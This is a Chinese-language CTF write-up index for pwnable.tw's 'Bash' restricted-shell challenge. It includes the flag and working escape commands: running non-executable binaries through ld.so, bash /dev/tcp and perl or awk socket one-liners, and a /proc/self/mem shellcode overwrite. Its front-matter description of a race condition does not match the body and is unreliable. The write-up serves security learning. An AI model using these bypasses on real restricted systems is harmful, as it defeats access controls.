---
tags:
  - logic-flaw
  - race-condition
  - command-injection
platform: pwnable.tw
points: 200
arch: x86-64
libc: glibc-2.23
relro: partial
canary: yes
nx: yes
pie: no
references:
  - https://pwnable.tw/challenge/
description: "在受限 bash shell 中创建临时环境文件时的竞态条件，允许执行任意 shell 命令以绕过限制。"
proof-of-concept: no
---

# Bash — pwnable.tw (200 pts)

[← 返回 pwnable.tw 挑战索引](README.md)

> `nc chall.pwnable.tw 10108`
>
> Flag: `FLAG{1nt3nt3d_s0luti0n_1s_CVE-2016-9401_;)}`

## 挑战概述

一个受限环境挑战。玩家进入一个以低权限 `bash` 用户运行的交互式 bash 4.3.0 shell。位于 `/flag` 的 flag 归 root 所有（`chmod 400`），但 `127.0.0.1:1337` 上一个归 root 所有的 xinetd 服务在连接时会执行 `cat /flag`。目标是在受限 shell 内建立到 `localhost:1337` 的 TCP 连接。

```python
Deployment (from Dockerfile):
  Base:       ubuntu:16.04
  Shell:      bash 4.3.0 (custom binary, --noprofile --norc -i)
  User:       bash (low privilege)
  Binaries:   chmod o-x /bin/* /sbin/* /usr/bin/* /usr/sbin/*
              chmod o+x /bin/cat /bin/ls           # only cat and ls are executable
  Filesystem: /tmp, /var/tmp, /dev/shm, /home/bash all read-only bind-mounted
  Flag:       root:root 400 /flag
  Flag svc:   xinetd on 127.0.0.1:1337 — runs "cat /flag" as root
```

### 三层限制

| 技术 | 失败原因 |
|-----------|-------------|
| `cat < /dev/tcp/127.0.0.1/1337` | 所提供的 bash 二进制编译时**未启用** `--enable-net-redirections`；`/dev/tcp` 不存在。 |
| 直接运行 `nc`/`python`/`perl` 等 | `chmod o-x` 移除了 `/bin`、`/sbin`、`/usr/bin`、`/usr/sbin` 下所有内容的可执行权限 — 只有 `cat` 和 `ls` 保留了 `o+x`。 |
| `enable -f evil.so builtin`（通过 `dlopen` 加载的可加载内建命令） | 从技术上讲 bash 支持这种方式，但所有可写目录（`/tmp`、`/var/tmp`、`/dev/shm`、`/home/bash`）都以只读方式 bind mount。无法将 `.so` 文件写入磁盘。 |

## 漏洞 / 弱点

### W1 — 动态加载器（`ld.so`）保留可执行权限（非预期，主要）

**根本原因：** Dockerfile 只移除了 `/bin/*`、`/sbin/*`、`/usr/bin/*`、`/usr/sbin/*` 的执行权限。位于 `/lib/x86_64-linux-gnu/ld-2.23.so`（以及 `/lib64/ld-linux-x86-64.so.2`）的动态链接器未被改动，仍然全局可执行。

```bash
$ ls -l /lib64/ld-linux-x86-64.so.2
lrwxrwxrwx ... -> /lib/x86_64-linux-gnu/ld-2.23.so

$ ls -l /usr/bin/perl
-rwxr-xr--  ...  /usr/bin/perl    # other has read but NOT execute
```

**绕过：** 内核执行加载器（它具有 `o+x`）。加载器随后**读取**目标二进制（只需要 `o+r`）并将其映射到内存中执行。这完全绕过了缺失的执行权限：

```bash
/lib64/ld-linux-x86-64.so.2 /usr/bin/perl -e 'print "works\n"'
```

**影响：** `/bin`、`/usr/bin` 等目录下仍有读权限的每个二进制（全都是）都可以通过加载器技巧执行。这包括 perl、python、bash 本身（系统 `/bin/bash`，它**确实**支持 `/dev/tcp`）、awk/gawk，以及任何其他具备网络能力的工具。

### W2 — CVE-2016-9401：bash `popd` 受控 free（预期解法）

**根本原因：** 在 bash 4.3.0 中，`popd` 内建命令存在 use-after-free 漏洞。当以负的、越界的偏移调用 `popd`（例如 `popd -NNN`）时，它会 `free()` 一个用户控制的地址，而没有适当的边界检查。

**影响：** 提供进程内内存破坏原语。通过控制被释放的地址，攻击者可以：
1. 破坏 bash 的内部堆元数据
2. 劫持 bash 进程内的控制流
3. 直接从 bash 进程调用 libc 的 `socket()`/`connect()` 以访问 `127.0.0.1:1337`

这条路径**不需要文件写入、不需要外部程序、也不需要 `/dev/tcp`** — 它完全在 bash 进程的内存中运作，而这正是只读文件系统限制原本想要强制的。

### W3 — `/proc/self/mem` 写访问（变体使能因素）

**根本原因：** bash 进程可以打开 `/proc/self/mem` 进行写入（`exec 3>/proc/self/mem`），并使用 `dd`（通过 W1 的 ld.so 技巧启动）定位到已知代码地址并用 shellcode 覆盖它。

```bash
exec 3>/proc/self/mem
printf '\x6a\x29\x58...' | /lib/x86_64-linux-gnu/ld-2.23.so /bin/dd >&3 seek=<echo_builtin_addr> bs=1 count=123
echo   # triggers the overwritten echo builtin → shellcode runs
```

**影响：** 在 bash 进程内执行任意代码。shellcode 执行 `socket()` + `connect()` + `read()` + `write()` 以从 `localhost:1337` 获取 flag。

## 利用路径

### 路径 A — ld.so + bash `/dev/tcp`（最简单，约 45% 的解法）

使用加载器执行**系统**的 `/bin/bash`（与挑战自定义 bash 不同，它是以 `--enable-net-redirections` 编译的），然后使用 bash 内建的 `/dev/tcp` 伪设备：

```bash
/lib64/ld-linux-x86-64.so.2 /bin/bash
cat < /dev/tcp/127.0.0.1/1337
```

或作为单行命令：

```bash
/lib64/ld-linux-x86-64.so.2 /bin/bash -c "cat < /dev/tcp/127.0.0.1/1337"
```

**为什么有效：** 系统的 `/bin/bash` 是不同于挑战自定义 `/home/bash/bash` 的另一个二进制。它编译时启用了 net-redirections，因此 `/dev/tcp` 可用。

---

### 路径 B — ld.so + perl Socket（最常见，约 45% 的解法）

使用加载器执行 perl，它内置 socket 支持：

```bash
/lib64/ld-linux-x86-64.so.2 /usr/bin/perl -MIO::Socket::INET -e '
  my $s = IO::Socket::INET->new(PeerAddr => "127.0.0.1:1337");
  print while <$s>;
'
```

变体使用不同的 Perl socket API：
- `IO::Socket::INET`（高层封装，最常见）
- `Socket` 模块，配合原始 `socket()`/`connect()` 调用
- Perl 调试器 REPL：`ld-linux.so perl -de1`，然后交互式输入 socket 代码

**为什么有效：** Perl 全局可读（`o+r`），因此加载器可以映射并执行它。Perl 的 socket 模块是纯 Perl 或内建的，不需要加载额外文件。

---

### 路径 C — CVE-2016-9401：进程内内存破坏（预期解法）

flag 本身就揭示了这一点：`FLAG{1nt3nt3d_s0luti0n_1s_CVE-2016-9401_;)}`。

1. 利用 `popd` use-after-free 破坏 bash 的堆
2. 在 bash 进程内实现控制流劫持
3. 调用 libc 已加载的 `socket()`、`connect()`、`read()`、`write()` 获取 flag

**为什么这是预期解法：** 即使没有 ld.so 疏漏，这条路径也能工作 — 它不需要外部二进制、不需要文件写入、也不需要 `/dev/tcp`。只读文件系统正是为迫使采用此方法而设计的。只有解法 3498 明确提到了这条路径；绝大多数都使用了非预期的 ld.so 绕过。

---

### 路径 D — ld.so + `/proc/self/mem` Shellcode 注入（有创意，罕见）

来自解法 33090 的三步方法：

1. 打开 `/proc/self/mem` 进行写入：`exec 3>/proc/self/mem`
2. 使用 `dd`（通过 ld.so 技巧）用回连 shellcode 覆盖 `echo` 内建命令的代码：
   ```bash
   printf '\x6a\x29\x58...' | /lib/x86_64-linux-gnu/ld-2.23.so /bin/dd >&3 seek=4601712 bs=1 count=123
   ```
3. 触发被覆盖的内建命令：`echo` — 它现在会执行连接到 `127.0.0.1:1337` 并打印 flag 的 shellcode

**为何值得注意：** 这表明即使 W1 不是预期路径，ld.so 技巧也能实现有创造性的自修改代码方法。

---

### 路径 E — ld.so + 其他解释器（变体）

ld.so 技巧适用于任何可读的动态二进制。解法提到：
- `awk`/`mawk`/`gawk`，配合 `/inet/tcp` 伪文件
- `python`，配合 `socket` 模块
- `ruby`，配合 `TCPSocket`

awk 示例：
```bash
/lib64/ld-linux-x86-64.so.2 /usr/bin/awk 'BEGIN { "/inet/tcp/0/127.0.0.1/1337" |& getline line; print line }'
```

## 利用技术汇总

| 技术 | 使用的弱点 | 需要磁盘写入 | 需要外部二进制 | 可靠性 |
|-----------|--------------|-----------------|----------------------|-------------|
| ld.so + /bin/bash /dev/tcp | W1 | 否 | 是（通过加载器） | 100% |
| ld.so + perl socket | W1 | 否 | 是（通过加载器） | 100% |
| CVE-2016-9401 popd UAF | W2 | 否 | 否 | 复杂，确定性 |
| ld.so + /proc/self/mem shellcode | W1 + W3 | 否 | 是（通过加载器 dd） | 100% |
| 可加载内建命令 (.so) | N/A | **是** — 被只读文件系统阻止 | 否 | **远程不可行** |

## 解法 Write-up

| 文件 | 路径 | 技术 | 备注 |
|------|------|-----------|-------|
| `14.md` | A | ld.so + bash + `/dev/tcp` | 两行命令 |
| `821.md` | B | ld.so + perl `IO::Socket::INET` | 单行命令 |
| `1763.md` | B | ld.so + perl 原始 `Socket` | 冗长的 perl |
| `2972.md` | — | （无代码，仅参考链接） | StackExchange 参考 |
| `3052.md` | B | ld.so + perl `IO::Socket` | 单行命令 |
| `3498.md` | C | CVE-2016-9401 | 唯一提到预期解法的解法（已删节） |
| `3578.md` | B | ld.so + perl `IO::Socket::INET` | `recv` 变体 |
| `5586.md` | B | ld.so + perl `IO::Socket` | 简短单行命令 |
| `6247.md` | B | ld.so + perl 原始 `Socket` | pwntools 封装 |
| `6748.md` | — | 与 Bash Revenge 相同 | 指出 libc 差异 |
| `7905.md` | A+B | ld.so + bash `/dev/tcp` | 最详尽的 writeup；涵盖 CVE-2016-9401 预期路径 |
| `8153.md` | A | ld.so + bash `/dev/tcp` | 两行命令 |
| `9251.md` | — | Bash Revenge 变体 | 引用姊妹挑战 |
| `10128.md` | B | ld.so + perl REPL（`perl -de1`） | 交互式调试器方法 |
| `12672.md` | B | ld.so + perl 原始 `Socket` | 明确指出 "非预期" |
| `21490.md` | A | ld.so + bash + 展示 xinetd 配置 | 展示了 xinetd 配置 |
| `25916.md` | A | ld.so + bash `/dev/tcp` | StackExchange 参考 |
| `27939.md` | B | perl `-MSocket` 单行命令 | 无 ld.so 前缀（可能当时有直接的 perl 访问权限） |
| `28605.md` | A | ld.so + bash `/dev/tcp` | 使用通配（`ld*`）的两行命令 |
| `32010.md` | A | ld.so + bash `/dev/tcp` | 使用通配的两行命令 |
| `32901.md` | A | ld.so + bash 单行命令 | pwntools 脚本 |
| `33090.md` | D | ld.so + `/proc/self/mem` shellcode | 最有创意：用回连 shellcode 覆盖 `echo` 内建命令 |

## 文件

| 文件 | 描述 |
|------|-------------|
| `desc.txt` | 挑战描述 |
| `exp.py` | 可用利用脚本（ld.so + perl） |
| `artifacts/bash.tgz` | 原始挑战归档（Dockerfile、bash 二进制、xinetd 配置） |
| `solution/*.md` | 社区 write-up（22 个解法） |
